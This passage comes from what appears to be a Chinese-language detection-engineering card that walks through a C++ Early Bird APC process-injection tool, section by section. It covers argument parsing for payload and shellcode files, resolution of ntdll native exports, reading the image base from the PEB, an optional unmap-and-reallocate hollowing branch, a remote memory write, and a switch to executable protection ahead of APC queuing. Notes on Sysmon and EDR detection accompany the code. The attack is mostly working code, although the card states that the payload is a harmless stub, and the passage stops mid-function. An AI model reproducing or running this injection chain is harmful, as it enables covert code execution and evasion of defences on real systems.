int parse_cli(int argc, char** argv, Options& opt, std::string& cfg, bool& explicit_cfg, bool& help) {
    for (int i = 1; i < argc; ++i) {
        // 先把当前参数拷成 std::string 再比较，后续日志拼装也直接复用；argv[0] 是程序名，不解析。
        const std::string a = argv[i];
        // --help 优先：立即返回 0，后续参数不再校验（由 main 打印用法后退出 0）。
        if (a == "--help") { help = true; return 0; }
        // --selftest 是无值开关：置位后继续处理后续参数。
        if (a == "--selftest") { opt.selftest = true; continue; }
        // 取下一个 argv 作为选项值；缺值时报 E_ARG 并返回 false。lambda 捕获 i 的引用以便前进下标。
        auto value = [&](std::string& dst) -> bool {
            if (i + 1 >= argc) { emit_log("ERROR", "fatal", 1, "missing argument value", "E_ARG: missing value"); return false; }
            dst = argv[++i]; return true;
        };
        // 需要值的选项逐个分派；值原样保存，路径的 UTF-8/长度校验与 log_level 枚举校验留到 main 统一处理。
        if (a == "--payload") { if (!value(opt.payload)) return 1; opt.has_payload = true; }
        else if (a == "--shellcode") { if (!value(opt.shellcode)) return 1; opt.has_shellcode = true; }
        else if (a == "--log-level") { if (!value(opt.log_level)) return 1; opt.has_log_level = true; }
        else if (a == "--config") { if (!value(cfg)) return 1; explicit_cfg = true; }
        else if (a == "--mode") { if (!value(opt.mode)) return 1; }
        else if (a == "--apc") { if (!value(opt.apc)) return 1; }
        else if (a == "--wait-ms") {
            // --wait-ms 单独校验：必须纯十进制并落在 100..600000，越界或非法一律 E_ARG（fatal，返回 1）。
            std::string v; if (!value(v)) return 1;
            if (!decimal_u32(v.c_str(), opt.wait_ms) || opt.wait_ms < kMinWaitMs || opt.wait_ms > kMaxWaitMs) {
                emit_log("ERROR", "fatal", 1, "--wait-ms must be 100..600000", "E_ARG: wait_ms"); return 1; }
        } else { emit_log("ERROR", "fatal", 1, "unknown argument: " + a, "E_ARG: unknown arg"); return 1; }
    }
    // 全部参数读完后统一校验枚举：--mode 只影响内存分支，--apc 只影响 APC 入队方式，非法值直接退出 1。
    if ((opt.mode != "alloc" && opt.mode != "unmap") || (opt.apc != "queue" && opt.apc != "nt")) {
        emit_log("ERROR", "fatal", 1, "--mode/--apc out of enum", "E_ARG: enum"); return 1; }
    return 0;
}
```
条件：见卡头前提；本段只读 `argv`，不访问文件、环境变量或子进程。
检测/噪声：无独立行为，随主流程（第 13 段「注入主链编排与挂起子进程创建」）触发。

### 7. JSON 配置文件加载与校验

本段读取 JSON 配置层：`CreateFileW` 打开路径，默认路径不存在时静默跳过（返回 0），显式 `--config` 不存在或不可读按 `E_ARG` 退出 1，其余打开失败按 `win32_rc` 分档；随后校验大小（0 字节以上、1 MiB 以内，否则 `E_JSON` 退出 3）、一次读完并核对读取字节数、拒绝 UTF-8 BOM 与非法 UTF-8，最后交给第 5 段解析器。解析器的 `Syntax` 映射为 `E_JSON`、`Type` 映射为 `E_VERIFY`，两者退出码均为 3。

```cpp
// EarlyBird注入.cpp 第 7/14 段：JSON 配置文件读取、大小/编码检查与字段解析

// 读取并严格解析 JSON 配置文件，结果写入 out。
// 输入：path 为 UTF-8 路径（经宽字符 API 打开）、explicit_cfg 表示是否由 --config 显式指定；
// 输出：out 中的字段值、has_* 标记与 unknown_count（可为部分结果，仅在返回 0 时使用）。
// 返回：0 成功（含默认路径不存在时跳过 JSON 层）；1 显式 --config 不存在或不可读（E_ARG）；
//       2 大小查询失败或读取 I/O 失败/短读（E_INTERNAL）；3 空文件、超过 1 MiB、带 UTF-8 BOM、
//       非 UTF-8、语法错误（E_JSON）或已知字段类型不符/重复键（E_VERIFY）。
int load_json_config(const std::string& path, bool explicit_cfg, JsonConfig& out) {
    // 用 CreateFileW 打开：路径按 UTF-8 传入后由宽字符 API 解释，只读、允许其他读者共享读，不创建文件。
    HANDLE h = CreateFileW(path.c_str(), GENERIC_READ, FILE_SHARE_READ, nullptr,
                           OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (h == INVALID_HANDLE_VALUE) {
        const DWORD e = GetLastError();
        // 默认路径不存在不算错误：跳过 JSON 层，继续用环境变量与编译宏（D02 第 3.2 节）。
        if (!explicit_cfg && (e == ERROR_FILE_NOT_FOUND || e == ERROR_PATH_NOT_FOUND)) return 0;
        // 其余打开失败：显式配置统一记 E_ARG 并返回 1；默认路径按 Win32 错误分档（拒绝访问为 4/E_PERM）。
        emit_log("ERROR", "config.load", explicit_cfg ? 1 : win32_rc(e), "config file not readable",
                 explicit_cfg ? "E_ARG: explicit config" : err_win32(win32_short(e), e));
        return explicit_cfg ? 1 : win32_rc(e);
    }
    // 先查大小再分配缓冲：空文件与超过 kMaxConfigBytes(1 MiB) 的文件不读入内存，直接按 E_JSON 退出 3；
    // GetFileSizeEx 失败按 E_INTERNAL 退出 2，两种情况都先关闭句柄。
    LARGE_INTEGER sz{};
    if (!GetFileSizeEx(h, &sz)) { CloseHandle(h);
        emit_log("ERROR", "config.load", 2, "config size query failed", err_win32("E_INTERNAL", GetLastError())); return 2; }
    if (sz.QuadPart <= 0 || static_cast<std::uint64_t>(sz.QuadPart) > kMaxConfigBytes) {
        CloseHandle(h); emit_log("ERROR", "config.load", 3, "config empty or >1 MiB", "E_JSON: size"); return 3; }
    // 大小已确认在 (0, 1 MiB] 内，按该长度分配字符串并一次读完；读完立即关闭句柄。
    std::string text(static_cast<std::size_t>(sz.QuadPart), '\0');
    DWORD got = 0;
    const BOOL ok = ReadFile(h, &text[0], static_cast<DWORD>(text.size()), &got, nullptr);
    CloseHandle(h);
    // 读取失败或实际读到字节数与文件大小不符（文件被截断）都按 E_INTERNAL 返回 2，不使用半截文本。
    if (!ok || got != text.size()) { emit_log("ERROR", "config.load", 2, "config read failed",
        err_win32("E_INTERNAL", GetLastError())); return 2; }
    // D02 要求 UTF-8 无 BOM：开头三字节为 EF BB BF 时按 E_JSON 拒绝，避免解析器把 BOM 当非法字符报语法错误。
    if (text.size() >= 3 && static_cast<unsigned char>(text[0]) == 0xEF &&
        static_cast<unsigned char>(text[1]) == 0xBB && static_cast<unsigned char>(text[2]) == 0xBF) {
        emit_log("ERROR", "config.load", 3, "UTF-8 BOM rejected", "E_JSON: BOM"); return 3; }
    // 整份文本必须是合法 UTF-8，否则按 E_JSON 退出 3。
    if (!utf8_valid(text)) { emit_log("ERROR", "config.load", 3, "invalid UTF-8", "E_JSON: utf8"); return 3; }
    // 交给第 5 段的严格解析器：Ok 才成功；Syntax 记 E_JSON，Type（已知字段类型不符或重复键）记 E_VERIFY；
    // 两类失败退出码都是 3，只是短码不同，调用方无需区分。
    const JsonResult r = JsonParser(text).parse(out);
    if (r != JsonResult::Ok)
        emit_log("ERROR", "config.load", 3, r == JsonResult::Syntax ? "JSON syntax error" :
                 "field type or duplicate key error",
                 r == JsonResult::Syntax ? "E_JSON: syntax" : "E_VERIFY: type");
    return r == JsonResult::Ok ? 0 : 3;
}
```
条件：见卡头前提；本段另需可读的 `cskf.json`（默认 `./cskf.json` 不存在时跳过），文件 ≤1 MiB、UTF-8 无 BOM。
检测/噪声：读取配置文件本身不产生目标侧改动；不创建子进程；失败或读取异常时写 `config.load`，`msg` 只写失败原因、`err` 只写短码与错误号，不输出配置字段值。

### 8. 受限文件读取与 PE32+ x64 头静态校验

本段负责两个自备文件的读入与静态校验：`read_limited_file` 先查大小再读入，按 Win32 错误分档返回 1（不存在）/4（拒绝访问）/2（I/O 失败或短读）/3（空文件或超过上限）；`rd16`、`rd32` 按小端拼字节；`pe_is_x64` 只解析本地 `<PAYLOAD_PATH>` 的 DOS/NT 头，核对 `MZ`、`PE\0\0` 签名、`Machine=0x8664`（AMD64）与可选头魔数 `0x20B`（PE32+），不符即返回 `false`，由 `main` 记 `E_VERIFY` 退出 3，从而把 32 位/WOW64 目标挡在创建子进程之前。

```cpp
// EarlyBird注入.cpp 第 8/14 段：受限文件读取、PE 头小端读取与 PE32+ x64 静态校验

// 读取整个文件到内存，读取前先按上限校验大小。
// 输入：path 为 UTF-16 路径；max_bytes 为该类文件上限（PE 64 MiB、桩 16 MiB）；label 用于日志区分 payload_pe 与 shellcode；
// 输出：out 为文件字节（失败时为空）。
// 返回：0 成功；打开失败按 Win32 错误分档为 1(E_NOT_FOUND)/4(E_PERM)/2(E_INTERNAL)；大小查询失败 2；
//       空文件或超过上限 3(E_VERIFY)；读取失败或短读 2(E_INTERNAL)。
int read_limited_file(const std::wstring& path, std::uint64_t max_bytes,
                      std::vector<std::uint8_t>& out, const char* label) {
    // 只读打开、允许其他读者共享读；要求文件已存在（OPEN_EXISTING），不创建、不写入、不删除。
    HANDLE h = CreateFileW(path.c_str(), GENERIC_READ, FILE_SHARE_READ, nullptr,
                           OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (h == INVALID_HANDLE_VALUE) {
        const DWORD e = GetLastError();
        // 不存在记 1/E_NOT_FOUND，拒绝访问记 4/E_PERM，其余记 2/E_INTERNAL；fatal 日志带 label 区分文件。
        emit_log("ERROR", "fatal", win32_rc(e), std::string(label) + " open failed", err_win32(win32_short(e), e));
        return win32_rc(e);
    }
    // 查大小：失败按 E_INTERNAL 返回 2；大小为 0 或超过 max_bytes 按 E_VERIFY 返回 3，不把超大文件读入内存。
    LARGE_INTEGER sz{};
    if (!GetFileSizeEx(h, &sz)) { CloseHandle(h); emit_log("ERROR", "fatal", 2,
        std::string(label) + " size query failed", err_win32("E_INTERNAL", GetLastError())); return 2; }
    if (sz.QuadPart <= 0 || static_cast<std::uint64_t>(sz.QuadPart) > max_bytes) {
        CloseHandle(h); emit_log("ERROR", "fatal", 3, std::string(label) + " size invalid", "E_VERIFY: size"); return 3; }
    // 按已校验的大小一次性读入；上限远小于 4 GiB，转 DWORD 给 ReadFile 不会截断；读完立即关闭句柄。
    out.assign(static_cast<std::size_t>(sz.QuadPart), 0);
    DWORD got = 0;
    const BOOL ok = ReadFile(h, out.data(), static_cast<DWORD>(out.size()), &got, nullptr);
    CloseHandle(h);
    // 读取失败或短读时清空 out（不留半截数据给后续 PE 头校验），按 E_INTERNAL 返回 2。
    if (!ok || got != out.size()) {
        const DWORD e = GetLastError(); out.clear();
        emit_log("ERROR", "fatal", 2, std::string(label) + " short read or I/O error", err_win32("E_INTERNAL", e));
        return 2;
    }
    return 0;
}

// 从字节缓冲读 16 位小端整数（PE 的 Machine、可选头 Magic 等字段均为小端）。
// 输入：p 指向至少 2 字节；返回：按小端拼合的值；边界检查由调用方负责。
std::uint16_t rd16(const std::uint8_t* p) {
    return static_cast<std::uint16_t>(p[0] | (static_cast<std::uint16_t>(p[1]) << 8));
}
// 从字节缓冲读 32 位小端整数（DOS 头 0x3C 处的 e_lfanew 等字段）。
// 输入：p 指向至少 4 字节；返回：按小端拼合的值；边界检查由调用方负责。
std::uint32_t rd32(const std::uint8_t* p) {
    return static_cast<std::uint32_t>(p[0]) | (static_cast<std::uint32_t>(p[1]) << 8) |
           (static_cast<std::uint32_t>(p[2]) << 16) | (static_cast<std::uint32_t>(p[3]) << 24);
}
// 静态校验 PE32+ x64：MZ -> e_lfanew(0x3C) -> "PE\0\0" -> Machine=0x8664 -> Magic=0x20B，
// 挡住 32 位/WOW64 目标；只解析本地文件头，不执行映像。
// 输入：pe 为已读入的文件字节；返回：true 表示是 AMD64 PE32+；false 表示不是 MZ/PE、偏移越界、
//       机器类型不是 0x8664 或可选头魔数不是 0x20B（调用方按 E_VERIFY 退出 3，不创建子进程）。
bool pe_is_x64(const std::vector<std::uint8_t>& pe) {
    // 至少要容纳 DOS 头（0x40 字节，含 0x3C 处的 e_lfanew）且前两字节为 "MZ"。
    if (pe.size() < 0x40 || pe[0] != 'M' || pe[1] != 'Z') return false;
    // e_lfanew 是 NT 头相对文件头的偏移：不得落在 DOS 头内（<0x40），且不超过 size-24，
    // 据此保证 4 字节签名与 20 字节 COFF 文件头在文件内；+24 处即 COFF 头之后可选头开头的 Magic 字段。
    const std::uint32_t lfanew = rd32(pe.data() + 0x3C);
    if (lfanew < 0x40 || lfanew > pe.size() - 24) return false;
    // 偏移+0 为 "PE\0\0" 签名；+4 为 COFF Machine（0x8664=IMAGE_FILE_MACHINE_AMD64）；
    // +24 为可选头魔数（0x20B=PE32+，0x10B 的 PE32/32 位目标在此被拒绝）。
    return std::memcmp(pe.data() + lfanew, "PE\0\0", 4) == 0 &&
           rd16(pe.data() + lfanew + 4) == 0x8664 && rd16(pe.data() + lfanew + 24) == 0x20B;
}
```
条件：见卡头前提；本段另需 `<PAYLOAD_PATH>` 指向自备无害 PE32+ x64 测试程序（≤64 MiB）、`<SHELLCODE_FILE>` 指向自备无害桩（1 B–16 MiB），两者只读。
检测/噪声：无独立行为，随主流程（第 13 段「注入主链编排与挂起子进程创建」）触发；本段只读本地文件，不创建进程，文件打开失败时记 `fatal`。

### 9. 子进程清理守卫与 ntdll 原生导出解析

本段先给出 `ChildGuard`：它接管 `CreateProcessW` 返回的进程与线程句柄，只要没有通过 `disarm()` 确认子进程已终止，析构时就对自建子进程调用 `TerminateProcess(hProcess, 1)` 并最多等待 2 秒，然后关闭两个句柄，从而杜绝挂起子进程残留；随后 `resolve_ntdll_exports` 从已加载的 `ntdll.dll` 取四个原生导出地址，只要求 `NtQueryInformationProcess`、`NtReadVirtualMemory` 以及当前分支会用到的那一个（`unmap` 需 `NtUnmapViewOfSection`，`nt` 需 `NtQueueApcThread`）非空，缺失时记 `fatal`（`E_INTERNAL`）并返回 2。

```cpp
// EarlyBird注入.cpp 第 9/14 段：子进程清理守卫与 ntdll 原生导出解析
// ---------- 子进程守卫：未确认正常退出就 TerminateProcess，杜绝挂起残留 ----------

// 子进程 RAII 守卫：持有 CreateProcessW 返回的进程与线程句柄；只要未确认子进程正常退出，
// 析构时就 TerminateProcess 并等待 2 秒，杜绝 CREATE_SUSPENDED 子进程残留，同时负责关闭两个句柄。
// 构造即接管句柄所有权；拷贝被禁止，避免同一句柄被重复 TerminateProcess / CloseHandle。
struct ChildGuard {
    HANDLE hProcess, hThread;   // 子进程与主线程句柄（来自 PROCESS_INFORMATION，由本守卫关闭）
    bool exited = false;        // 仅在进程对象已发信号（确认终止）后由 disarm() 置 true
    // 构造函数：仅接管句柄所有权，不调用任何 API，也不改变线程挂起状态。
    ChildGuard(HANDLE p, HANDLE t) : hProcess(p), hThread(t) {}
    ChildGuard(const ChildGuard&) = delete;
    ChildGuard& operator=(const ChildGuard&) = delete;
    // 析构：对未确认退出的子进程（恢复前失败、超时、异常展开）先 TerminateProcess(hProcess, 1) 并最多等 2 秒，
    // 再关闭线程与进程句柄；已 disarm 或句柄为空时只关句柄。析构不抛异常。
    ~ChildGuard() {
        // 子进程由本卡创建：恢复前失败、超时或异常都必须终止，不能留下 CREATE_SUSPENDED 残留。
        if (hProcess && !exited) { TerminateProcess(hProcess, 1); WaitForSingleObject(hProcess, 2000); }
        if (hThread) CloseHandle(hThread);
        if (hProcess) CloseHandle(hProcess);
    }
    // 标记子进程已在正常路径确认终止（WAIT_OBJECT_0 且已取退出码，或本函数已显式 TerminateProcess 并等待），
    // 析构时不再重复终止，只关闭句柄。
    void disarm() { exited = true; }  // 仅在进程对象已发信号（确认终止）后调用
};

// 从已加载的 ntdll.dll 解析四个原生导出地址，只要求当前分支会用到的函数非空。
// 输入：opt.mode（unmap 分支需要 NtUnmapViewOfSection）、opt.apc（nt 分支需要 NtQueueApcThread）；
// 输出：四个函数指针，未被要求的分支对应指针可能为空但后续不会被调用。
// 返回：0 成功；2 表示 ntdll.dll 未加载或必需导出缺失（fatal，E_INTERNAL），此时尚未创建子进程。
int resolve_ntdll_exports(const Options& opt, PfnNtQueryInformationProcess& pNtQueryInformationProcess,
                          PfnNtReadVirtualMemory& pNtReadVirtualMemory,
                          PfnNtUnmapViewOfSection& pNtUnmapViewOfSection,
                          PfnNtQueueApcThread& pNtQueueApcThread) {
    // ntdll.dll 由加载器映射进每个用户进程；GetModuleHandleW 不增加引用计数，因此无需配对 FreeLibrary。
    HMODULE ntdll = GetModuleHandleW(L"ntdll.dll");
    if (!ntdll) { emit_log("ERROR", "fatal", 2, "ntdll.dll not loaded", "E_INTERNAL: ntdll"); return 2; }
    // GetProcAddress 返回 FARPROC，必须按各原生 API 的真实原型 reinterpret_cast 后再调用，否则参数错位。
    pNtQueryInformationProcess = reinterpret_cast<PfnNtQueryInformationProcess>(GetProcAddress(ntdll, "NtQueryInformationProcess"));
    pNtReadVirtualMemory = reinterpret_cast<PfnNtReadVirtualMemory>(GetProcAddress(ntdll, "NtReadVirtualMemory"));
    pNtUnmapViewOfSection = reinterpret_cast<PfnNtUnmapViewOfSection>(GetProcAddress(ntdll, "NtUnmapViewOfSection"));
    pNtQueueApcThread = reinterpret_cast<PfnNtQueueApcThread>(GetProcAddress(ntdll, "NtQueueApcThread"));
    // 必选导出：NtQueryInformationProcess（取 PEB）与 NtReadVirtualMemory（读 PEB+0x10）；
    // 按分支选配：unmap 必须有 NtUnmapViewOfSection，apc=nt 必须有 NtQueueApcThread；缺失按 E_INTERNAL 返回 2。
    if (!pNtQueryInformationProcess || !pNtReadVirtualMemory ||
        (opt.mode == "unmap" && !pNtUnmapViewOfSection) || (opt.apc == "nt" && !pNtQueueApcThread)) {
        emit_log("ERROR", "fatal", 2, "required ntdll export missing", "E_INTERNAL: export"); return 2; }
    return 0;
}
```
条件：见卡头前提；本段另需进程已加载 `ntdll.dll`（x64 原生进程默认满足），目标系统导出的函数名与本段一致。
检测/噪声：无独立行为，随主流程（第 13 段「注入主链编排与挂起子进程创建」）触发；`ChildGuard` 的 `TerminateProcess` 只在后续步骤失败、超时或异常时发生。

### 10. 读取映像基址与按模式分配远程内存

本段在挂起子进程里取主映像基址并准备远程缓冲：`query_remote_image_base` 先调 `NtQueryInformationProcess(ProcessBasicInformation=0)`，核对 `ReturnLength == 0x30` 与 `PebBaseAddress` 非空，再用 `NtReadVirtualMemory` 从 `PEB+0x10` 读 8 字节 `ImageBaseAddress`，并核对读满 8 字节、非空、按 `0x1000` 页对齐，任一项不符返回 3（`E_VERIFY`），NTSTATUS 失败按 `nt_rc` 返回 4/3/2。`map_remote_memory` 按 `--mode` 分支：`unmap` 先 `NtUnmapViewOfSection` 解除原映像再在 `ImageBaseAddress` 重分配（返回地址不同即失败，该分支不可回滚），`alloc` 以 `lpAddress = nullptr` 在任意空闲地址分配 `PAGE_READWRITE` 私有页，不改原映像。

```cpp
// EarlyBird注入.cpp 第 10/14 段：从挂起子进程的 PBI/PEB 读取映像基址，并按模式分配远程内存

// 经 NtQueryInformationProcess(ProcessBasicInformation) 取 PEB 地址，再读取 PEB+0x10 的 ImageBaseAddress。
// 输入：hProcess 为挂起子进程句柄（CreateProcessW 返回，具备查询与读内存权限）；pNtQueryInformationProcess、
//       pNtReadVirtualMemory 为第 9 段解析的 ntdll 导出；输出：image_base 写入子进程主映像基址。
// 返回：0 成功；NTSTATUS 失败按 nt_rc 返回（4/E_PERM、3/E_VERIFY、2/E_INTERNAL）；
//       返回长度不是 0x30、PebBaseAddress 为空、读回字节数不符或基址为空/非 4 KiB 页对齐时返回 3（E_VERIFY）。
int query_remote_image_base(HANDLE hProcess, PfnNtQueryInformationProcess pNtQueryInformationProcess,
                            PfnNtReadVirtualMemory pNtReadVirtualMemory, PVOID& image_base) {
    // 1) ProcessBasicInformation(0)：检查 NTSTATUS 与 ReturnLength == 0x30 后取 PebBaseAddress(+0x08)。
    //    STATUS_INFO_LENGTH_MISMATCH=0xC0000004，STATUS_INVALID_HANDLE=0xC0000008，
    //    STATUS_ACCESS_DENIED=0xC0000022；>=0 为成功。
    CskfPbi pbi{}; ULONG ret_len = 0;
    const NTSTATUS st_pbi = pNtQueryInformationProcess(hProcess, kProcessBasicInformation, &pbi, sizeof(pbi), &ret_len);
    // NTSTATUS 失败：按 nt_rc 分档返回，日志的 err 字段记原始 NTSTATUS 的十六进制值。
    if (!NtSuccess(st_pbi)) { emit_log("ERROR", "pbi.fail", nt_rc(st_pbi),
            "NtQueryInformationProcess failed", err_nt(nt_short(st_pbi), st_pbi)); return nt_rc(st_pbi); }
    // 即使 API 成功也要核对实际写入长度与 PEB 指针：长度不是 0x30 说明结构体定义与目标系统不符，按 E_VERIFY 返回 3。
    if (ret_len != kExpectedPbiSize || !pbi.PebBaseAddress) {
        emit_log("ERROR", "pbi.fail", 3, "unexpected PBI size or null PebBaseAddress", "E_VERIFY: PBI layout mismatch");
        return 3;
    }
    // 记录 PEB 地址供后续对照；%p 在 MSVC 下按指针宽度输出（x64 为 16 位十六进制）。
    char hexbuf[32];
    std::snprintf(hexbuf, sizeof(hexbuf), "0x%p", pbi.PebBaseAddress);
    emit_log("INFO", "peb.ok", 0, std::string("PebBaseAddress=") + hexbuf + " PBI_SIZE=0x30");
    // 2) x64 PEB 的 ImageBaseAddress 在 +0x10（+0x08 是 Mutant，套 32 位偏移会读错）。
    //    读 8 字节并核对 NumberOfBytesRead、非空与 0x1000 页对齐。
    SIZE_T read_bytes = 0;
    // 先把 PEB 指针转 ULONG_PTR 做字节偏移加法，再转回 PVOID，避免对 void* 直接做算术（非标准扩展）。
    PVOID peb_field = reinterpret_cast<PVOID>(reinterpret_cast<ULONG_PTR>(pbi.PebBaseAddress) + kPebImageBaseOffset);
    const NTSTATUS st_peb = pNtReadVirtualMemory(hProcess, peb_field, &image_base, sizeof(image_base), &read_bytes);
    // 读失败按 NTSTATUS 分档返回（4/3/2）；跨进程读由内核完成，权限不足或地址异常都在这里暴露。
    if (!NtSuccess(st_peb)) { emit_log("ERROR", "peb.fail", nt_rc(st_peb),
            "NtReadVirtualMemory(PEB+0x10) failed", err_nt(nt_short(st_peb), st_peb)); return nt_rc(st_peb); }
    // 核对读满 8 字节、基址非空且按 4 KiB 页对齐（PE 映像基址为分配粒度整数倍），否则按 E_VERIFY 返回 3。
    if (read_bytes != sizeof(image_base) || !image_base || (reinterpret_cast<ULONG_PTR>(image_base) % 0x1000) != 0) {
        emit_log("ERROR", "peb.fail", 3, "invalid ImageBaseAddress from PEB+0x10", "E_VERIFY: ImageBaseAddress"); return 3; }
    // 基址写入日志，供与调试器 !peb、VirtualQueryEx 输出对照。
    std::snprintf(hexbuf, sizeof(hexbuf), "0x%p", image_base);
    emit_log("INFO", "imagebase.ok", 0, std::string("ImageBaseAddress=") + hexbuf + " from PEB+0x10");
    return 0;
}

// 按 --mode 在远程进程准备可写内存：alloc 在任意空闲地址分配；unmap 先解除原映像再在原基址重分配。
// 输入：hProcess、image_base（来自 PEB）、bytes（桩长度，写入/改保护/刷新共用同一长度）、
//       pNtUnmapViewOfSection（仅 unmap 分支使用）；输出：remote_base 为远程缓冲基址。
// 返回：0 成功；unmap 失败按 nt_rc（4/3/2）；VirtualAllocEx 失败按 win32_rc（4/2）；
//       unmap 分支分配地址不等于 image_base 时返回 3（E_VERIFY）。失败时由调用方作用域内的 ChildGuard 终止子进程。
int map_remote_memory(const Options& opt, HANDLE hProcess, PVOID image_base, DWORD bytes,
                      PfnNtUnmapViewOfSection pNtUnmapViewOfSection, PVOID& remote_base) {
    // 3) 两条内存路径。unmap 分支解除原映像且不可回滚，后续失败只能终止子进程；
    //    alloc 分支保留原映像，只在空闲地址分配私有内存，稳定性更好且不触发 Sysmon 25。
    if (opt.mode == "unmap") {
        // 解除原主映像视图：此步一旦成功，原映像映射就不可恢复，任何后续失败都只能放弃该子进程。
        const NTSTATUS st_unmap = pNtUnmapViewOfSection(hProcess, image_base);
        if (!NtSuccess(st_unmap)) { emit_log("ERROR", "unmap.fail", nt_rc(st_unmap),
                "NtUnmapViewOfSection(ImageBaseAddress) failed", err_nt(nt_short(st_unmap), st_unmap));
            return nt_rc(st_unmap); }
        emit_log("INFO", "unmap.ok", 0, "original image view unmapped at ImageBaseAddress");
        // 在刚解映射的 image_base 处重新分配：MEM_RESERVE|MEM_COMMIT 一次保留并提交，初始保护 PAGE_READWRITE。
        remote_base = VirtualAllocEx(hProcess, image_base, bytes, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
        if (!remote_base) { const DWORD e = GetLastError(); emit_log("ERROR", "alloc.fail", win32_rc(e),
                "VirtualAllocEx at ImageBaseAddress failed", err_win32(win32_short(e), e)); return win32_rc(e); }
        // 必须正好落在原 ImageBaseAddress：否则 PEB 中的基址与桩所在位置不一致，按 E_VERIFY 终止（unmap 分支无法回滚）。
        if (remote_base != image_base) { emit_log("ERROR", "alloc.fail", 3,
                "VirtualAllocEx base differs from ImageBaseAddress", "E_VERIFY: base mismatch"); return 3; }
    } else {
        // 默认 alloc 分支：lpAddress 传 nullptr 由系统挑选空闲基址，不动原映像；
        // MEM_COMMIT|MEM_RESERVE 一次保留并提交，初始为 PAGE_READWRITE（写入前不可执行）。
        remote_base = VirtualAllocEx(hProcess, nullptr, bytes, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
        if (!remote_base) { const DWORD e = GetLastError(); emit_log("ERROR", "alloc.fail", win32_rc(e),
                "VirtualAllocEx failed", err_win32(win32_short(e), e)); return win32_rc(e); }
    }
    // 统一记录分配结果：保护属性 PAGE_READWRITE(0x04)、大小与远程基址；后续写入、改保护与 APC 入队都引用该基址。
    char hexbuf[32];
    std::snprintf(hexbuf, sizeof(hexbuf), "0x%p", remote_base);
    emit_log("INFO", "alloc.ok", 0, std::string("remote memory allocated: protect=PAGE_READWRITE (0x04) size=") +
             std::to_string(bytes) + " base=" + hexbuf);
    return 0;
}
```
条件：见卡头前提；本段另需子进程确实处于 `CREATE_SUSPENDED` 状态且为 x64 原生进程（PEB `+0x10` 才是 `ImageBaseAddress`），`--mode unmap` 时原映像可被解除映射。
检测/噪声：`NtUnmapViewOfSection` 后基址变为 `MEM_PRIVATE` 可执行页，可能命中 Sysmon 25（`ProcessTampering`）；`alloc` 仅在子进程内新增私有可执行页；跨进程读内存与分配依赖 ETW-TI 或 EDR 钩子观测。失败时写 `pbi.fail`/`peb.fail`/`unmap.fail`/`alloc.fail`。

### 11. 写入无害桩、修改内存保护并排队 APC

本段把桩写入远程内存并把入口排入挂起主线程的 APC 队列：`write_and_protect_remote` 在 `PAGE_READWRITE` 状态下用 `WriteProcessMemory` 写入桩字节并核对 `written == bytes`（短写返回 3），随后 `VirtualProtectEx` 改为 `PAGE_EXECUTE_READ`（回改前保护值只用于日志），`FlushInstructionCache` 失败仅记 `WARN` 不中止。`queue_apc_before_resume` 在 `ResumeThread` 之前入队：`--apc nt` 调 `NtQueueApcThread`，`--apc queue` 调 `QueueUserAPC`，两条路径都把 `remote_base` 同时作为 APC 例程地址和首参（x64 下落在 `rcx`），失败按 `nt_rc`/`win32_rc` 返回 4 或 2，此时线程仍挂起，由 `ChildGuard` 终止子进程；两个函数共用调用方传入的 `hexbuf`，`apc.queued` 的 `entry` 字段沿用 `protect.ok` 写入的旧保护值（原实现如此，本步不重新格式化 `remote_base`）。

```cpp
// EarlyBird注入.cpp 第 11/14 段：远程写入无害桩、改执行保护、刷新指令缓存与 APC 入队

// 向远程缓冲写入桩字节，写入后改为 PAGE_EXECUTE_READ 并刷新指令缓存。
// 输入：hProcess；remote_base 为第 10 段分配的 PAGE_READWRITE 区域；stub 为桩字节；bytes 为其长度（stub.size() 转来）；
//       hexbuf 为调用方（run_inject）持有的 32 字节十六进制缓冲，本函数把旧保护值格式化进去供 protect.ok 使用。
// 返回：0 成功；WriteProcessMemory/VirtualProtectEx 失败按 win32_rc（4/E_PERM 或 2/E_INTERNAL）；
//       实际写入字节数少于 bytes 的短写返回 3（E_VERIFY）。FlushInstructionCache 失败只记 WARN 不中止。
int write_and_protect_remote(HANDLE hProcess, PVOID remote_base, const std::vector<std::uint8_t>& stub, DWORD bytes,
                             char (&hexbuf)[32]) {
    // 4) 先 RW 写入并核对 written == bytes（防短写），再改 PAGE_EXECUTE_READ(0x20)，
    //    避免长期 RWX 私有页；获取旧保护后刷新指令缓存（失败仅 WARN，不中止）。
    SIZE_T written = 0;
    // 当前页仍是 PAGE_READWRITE，允许写入；返回值失败时按 Win32 错误分档返回，written 的值不再使用。
    if (!WriteProcessMemory(hProcess, remote_base, stub.data(), bytes, &written)) {
        const DWORD e = GetLastError();
        emit_log("ERROR", "write.fail", win32_rc(e), "WriteProcessMemory failed", err_win32(win32_short(e), e));
        return win32_rc(e);
    }
    // 防短写：API 返回成功但实际写入字节数少于桩长度时，远程内存只有半截桩，按 E_VERIFY 返回 3，不进入改保护与 APC 入队。
    if (written != bytes) { emit_log("ERROR", "write.fail", 3, "WriteProcessMemory short write", "E_VERIFY: short write"); return 3; }
    // 只记写入长度 bytes 字段，不记录桩字节内容（D02 脱敏规则）。
    emit_log("INFO", "write.ok", 0, "harmless stub written", "", static_cast<long long>(written));
    // 把刚写入的页从 PAGE_READWRITE 改为 PAGE_EXECUTE_READ：可执行但不可写，避免留下长期 RWX 私有页；
    // old_protect 接回修改前的保护值；写进 hexbuf 后该缓冲会一直被后续的 apc.queued 沿用，此处不改写它的语义。
    DWORD old_protect = 0;
    if (!VirtualProtectEx(hProcess, remote_base, bytes, PAGE_EXECUTE_READ, &old_protect)) {
        const DWORD e = GetLastError();
        emit_log("ERROR", "protect.fail", win32_rc(e), "VirtualProtectEx(PAGE_EXECUTE_READ) failed", err_win32(win32_short(e), e));
        return win32_rc(e);
    }
    std::snprintf(hexbuf, sizeof(hexbuf), "0x%X", old_protect);
    emit_log("INFO", "protect.ok", 0, std::string("remote protection changed: old=0x") + hexbuf +
             " new=0x20 (PAGE_EXECUTE_READ)");
    // 刷新目标进程的指令缓存，确保其核心取到新写入的指令；失败属保守性告警，记 WARN（err 写 E_INTERNAL 与错误码）后继续排 APC。
    if (!FlushInstructionCache(hProcess, remote_base, bytes))
